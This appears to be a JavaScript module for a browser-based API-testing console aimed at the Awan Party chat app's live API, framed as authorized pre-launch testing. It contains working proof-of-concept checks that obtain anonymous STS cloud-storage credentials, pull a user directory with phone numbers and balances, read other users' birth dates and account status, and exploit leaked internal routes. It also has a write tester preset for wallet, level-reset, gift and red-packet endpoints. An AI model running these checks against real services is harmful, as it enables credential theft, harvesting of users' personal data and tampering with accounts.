/* ============================================================
   Awan Party - findings checks + endpoint map + write tester.
   Local console only. Token stays in browser storage.
   ============================================================ */

const AW = { map: [], token: '', busy: false };

function awH(s) { return esc(s == null ? '' : String(s)); }
function awVal(id) { const el = document.getElementById(id); return el ? String(el.value || '').trim() : ''; }
function awOut(id, kind, html) {
  const el = document.getElementById(id);
  if (el) el.innerHTML = '<div class="status ' + kind + '"><span class="dot"></span>' + html + '</div>';
}
function awLoadToken() {
  try { AW.token = localStorage.getItem('apitest:token') || ''; } catch {}
  const el = document.getElementById('aw_token');
  if (el) el.value = AW.token;
}
function awSaveToken() {
  AW.token = awVal('aw_token');
  try { localStorage.setItem('apitest:token', AW.token); } catch {}
}
async function awPost(path, body) {
  const r = await fetch(path, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });
  const d = await r.json().catch(() => ({ ok: false, error: 'bad JSON' }));
  if (!r.ok || d.ok === false) throw new Error(d.error || ('HTTP ' + r.status));
  return d;
}
async function awCall(path, method, query, body, auth) {
  const d = await awPost('/api/awan/call', {
    host: 'api.awanparty.com', path, method: method || 'GET',
    token: auth === false ? '' : AW.token, query: query || {}, body: body || null,
  });
  return d;
}

const AW_PATHS = {
  sts: '/cos/sts',
  pii: '/activity/freight-user',
  profile: '/user/user-profile',
  wallet: '/gold/balance',
  props: '/material/props-store/list',
  backpack: '/material/props-store/backpack',
  levelReset: '/user/user-level/reset',
  giftLucky: '/gift/give/lucky-gift',
  redPacket: '/game/red-packet/send',
};
function awPathFor(key) {
  const want = AW_PATHS[key] || '';
  const hit = AW.map.find(x => x.path === want) || AW.map.find(x => x.path.includes(want));
  return hit ? '/' + hit.hash : '';
}

function awView() {
  return `
  <div class="view" id="view_awan">
    <h2>Awan Party</h2>
    <p class="sub">Authorized pre-launch testing for <code>com.chat.awanparty</code>. Findings checks, internal endpoint map and a write tester.
    Token is kept in this browser only. Use only on your own app.</p>
    <div class="cards">

      <div class="card">
        <h3><span class="card-title-left">Findings checks</span> <span class="chip warn">read-only proofs</span></h3>
        <div class="row">
          <div><label>Bearer token</label><input id="aw_token" placeholder="paste token (kept locally)"></div>
          <div><label>Account id (short)</label><input id="aw_account" value="1053266"></div>
        </div>
        <div class="inline">
          <button class="secondary" onclick="awCheckSTS()">STS exposure</button>
          <button class="secondary" onclick="awCheckPII()">Phone/balance leak</button>
          <button class="secondary" onclick="awCheckProfile()">Profile DOB/status</button>
          <button class="secondary" onclick="awCheckMethod()">Method error leak</button>
        </div>
        <div id="aw_checks" class="out"></div>
      </div>

      <div class="card">
        <h3><span class="card-title-left">Write tester</span> <span class="chip accent">POST/PUT/PATCH/DELETE</span></h3>
        <div class="row">
          <div><label>Method</label><select id="aw_method"><option>POST</option><option>GET</option><option>PUT</option><option>PATCH</option><option>DELETE</option></select></div>
          <div><label>Path</label><input id="aw_path" placeholder="/hash route"></div>
          <div><label>Query (k=v per line)</label><textarea id="aw_query" rows="2"></textarea></div>
        </div>
        <div class="row"><div><label>JSON body</label><textarea id="aw_body" rows="4" placeholder="{}"></textarea></div></div>
        <div class="inline">
          <button onclick="awSend()">Send</button>
          <button class="secondary" onclick="awUse('wallet')">Wallet</button>
          <button class="secondary" onclick="awUse('props')">Props store</button>
          <button class="secondary" onclick="awUse('backpack')">Backpack</button>
          <button class="secondary" onclick="awUse('levelReset')">Level reset</button>
          <button class="secondary" onclick="awUse('giftLucky')">Lucky gift</button>
          <button class="secondary" onclick="awUse('redPacket')">Red packet</button>
        </div>
        <div id="aw_out" class="out"></div>
        <pre id="aw_resp" class="out" style="max-height:320px;overflow:auto"></pre>
      </div>

      <div class="card">
        <h3><span class="card-title-left">Internal endpoint map</span> <span class="chip info">from error leak</span></h3>
        <p class="desc">The gateway leaked its internal service and route for every hashed path. Filter and reuse a route in the write tester.</p>
        <div class="row"><div><label>Filter</label><input id="aw_filter" placeholder="gift, wallet, props, level, room…" oninput="awRenderMap()"></div></div>
        <div id="aw_map" class="table-container" style="max-height:420px;"><div class="empty" style="border:0;">Loading…</div></div>
      </div>

    </div>
  </div>`;
}

async function awLoadMap() {
  try {
    const r = await fetch('/api/awan/endpoints', { cache: 'no-store' });
    const d = await r.json();
    AW.map = d.items || [];
    awRenderMap();
  } catch (e) {
    awOut('aw_checks', 'bad', 'endpoint map: ' + awH(e.message));
  }
}
function awRenderMap() {
  const box = document.getElementById('aw_map');
  if (!box) return;
  const q = awVal('aw_filter').toLowerCase();
  const rows = AW.map.filter(x => !q || (x.path + ' ' + x.service).toLowerCase().includes(q)).slice(0, 200);
  box.innerHTML = '<table><thead><tr><th>Internal path</th><th>Service</th><th>Hash</th><th>Write</th><th></th></tr></thead><tbody>' +
    rows.map(x => '<tr><td>' + awH(x.path) + '</td><td class="log">' + awH(x.service.replace('rc-service-', '')) + '</td>' +
      '<td class="log">' + awH(x.hash.slice(0, 8)) + '…</td><td>' + (x.method_ok ? '<span class="chip info">yes</span>' : '<span class="desc">GET</span>') + '</td>' +
      '<td><button class="secondary" style="padding:2px 8px;font-size:11px;" onclick="awPick(\'' + awH(x.hash) + '\')">Use</button></td></tr>').join('') +
    '</tbody></table>';
}
function awPick(hash) {
  document.getElementById('aw_path').value = '/' + hash;
  document.getElementById('aw_method').value = 'POST';
  switchTab('awan');
}
function awUse(key) {
  const p = awPathFor(key);
  if (p) { document.getElementById('aw_path').value = p; document.getElementById('aw_method').value = (key === 'profile' || key === 'wallet' || key === 'props' || key === 'backpack') ? 'GET' : 'POST'; }
}

async function awCheckSTS() {
  awSaveToken();
  awOut('aw_checks', 'info', 'Requesting STS endpoint without a token…');
  try {
    const p = awPathFor("sts"); if (!p) return awOut("aw_checks", "warn", "Endpoint map not loaded yet - reload the tab.");
    const d = await awCall(p, 'GET', {}, null, false);
    const j = d.body || {};
    const b = j.body || {};
    const ok = d.status === 200 && b.tmpSecretId;
    awOut('aw_checks', ok ? 'bad' : 'ok',
      ok ? '<b>Vulnerable.</b> Anonymous STS credentials issued · bucket <code>' + awH(b.bucket) + '</code> · region ' + awH(b.region) +
        ' · prefix ' + awH(b.prefix) + ' · expires ' + awH(b.expiration) + ' (secrets redacted)'
        : 'STS endpoint returned ' + awH(d.status) + ' — ' + awH((j.errorMsg || '').slice(0, 80)));
  } catch (e) { awOut('aw_checks', 'bad', awH(e.message)); }
}
async function awCheckPII() {
  awSaveToken();
  awOut('aw_checks', 'info', 'Checking the directory endpoint…');
  try {
    const p = awPathFor("pii"); if (!p) return awOut("aw_checks", "warn", "Endpoint map not loaded yet.");
    const d = await awCall(p, 'GET');
    const j = d.body || {};
    const b = j.body;
    if (!Array.isArray(b)) return awOut('aw_checks', 'warn', 'HTTP ' + awH(d.status) + ' · ' + awH((b && j.errorMsg) || 'no list'));
    const withPhone = b.filter(x => x.phoneNumber);
    const sample = b.slice(0, 3).map(x => awH(x.account) + ' ' + awH((x.phoneNumber || '').slice(0, 4) + '***') + ' bal ' + Number(x.balance || 0).toLocaleString()).join('<br>');
    awOut('aw_checks', withPhone.length ? 'bad' : 'ok',
      '<b>' + b.length + ' users</b> · ' + withPhone.length + ' with phone · ' + b.filter(x => x.balance != null).length + ' with balance<br>' + sample);
  } catch (e) { awOut('aw_checks', 'bad', awH(e.message)); }
}
async function awCheckProfile() {
  awSaveToken();
  awOut('aw_checks', 'info', 'Loading own profile…');
  try {
    const p = awPathFor("profile"); if (!p) return awOut("aw_checks", "warn", "Endpoint map not loaded yet.");
    const d = await awCall(p, 'GET', { userId: '2126963811359916034' });
    const j = d.body || {};
    const b = j.body || {};
    awOut('aw_checks', 'ok', '<b>' + awH(b.userNickname) + '</b> · account ' + awH(b.account) + ' · DOB ' + awH(b.bornYear) + '-' + awH(b.bornMonth) + '-' + awH(b.bornDay) +
      ' · status ' + awH(b.accountStatus) + ' · freeze ' + awH(b.freezingTime) + '<br><span class="log">Change userId in the write tester to check another profile.</span>');
  } catch (e) { awOut('aw_checks', 'bad', awH(e.message)); }
}
async function awCheckMethod() {
  awSaveToken();
  awOut('aw_checks', 'info', 'POSTing to a GET route…');
  try {
    const p = awPathFor("profile"); if (!p) return awOut("aw_checks", "warn", "Endpoint map not loaded yet.");
    const d = await awCall(p, 'POST', {}, {});
    const j = d.body || {};
    const b = j.body || {};
    awOut('aw_checks', 'warn', 'HTTP ' + awH(d.status) + ' · ' + awH(j.errorCodeName) + ' · ' + awH((j.errorMsg || '').slice(0, 160)));
  } catch (e) { awOut('aw_checks', 'bad', awH(e.message)); }
}

async function awSend() {
  if (AW.busy) return;
  awSaveToken();
  const path = awVal('aw_path');
  if (!/^\//.test(path)) { awOut('aw_out', 'warn', 'Path must start with /.'); return; }
  const method = awVal('aw_method');
  let body = null;
  if (method !== 'GET') { try { body = awVal('aw_body') ? JSON.parse(awVal('aw_body')) : {}; } catch { awOut('aw_out', 'warn', 'Body is not valid JSON.'); return; } }
  const query = {};
  for (const line of awVal('aw_query').split('\n')) { const i = line.indexOf('='); if (i > 0) query[line.slice(0, i).trim()] = line.slice(i + 1).trim(); }
  AW.busy = true;
  awOut('aw_out', 'info', 'Sending ' + method + '…');
  try {
    const d = await awCall(path, method, query, body);
    const j = d.body || {};
    const b = j.body || {};
    const cls = d.status >= 200 && d.status < 300 ? 'ok' : d.status === 401 || d.status === 403 ? 'warn' : 'bad';
    awOut('aw_out', cls, 'HTTP ' + awH(d.status) + ' · ' + awH(j.errorCodeName || '') + ' · ' + awH((j.errorMsg || '').slice(0, 160)));
    document.getElementById('aw_resp').textContent = typeof d.body === 'string' ? d.body : JSON.stringify(d.body, null, 2);
  } catch (e) {
    awOut('aw_out', 'bad', awH(e.message));
  } finally {
    AW.busy = false;
  }
}

function awMount() {
  if (document.getElementById('view_awan')) return;
  const views = document.getElementById('views');
  const bar = document.getElementById('tabbar');
  if (!views || !bar) return;
  views.insertAdjacentHTML('beforeend', awView());
  const b = document.createElement('button');
  b.className = 'tab'; b.dataset.tab = 'awan'; b.textContent = 'Awan Party';
  b.onclick = () => switchTab('awan');
  bar.appendChild(b);
  if (typeof navBuild === 'function') navBuild();
  awLoadToken();
  awLoadMap();
}

(function () {
  let n = 0;
  const t = setInterval(() => {
    if (document.getElementById('view_sql')) { clearInterval(t); awMount(); }
    if (++n > 200) clearInterval(t);
  }, 200);
})();
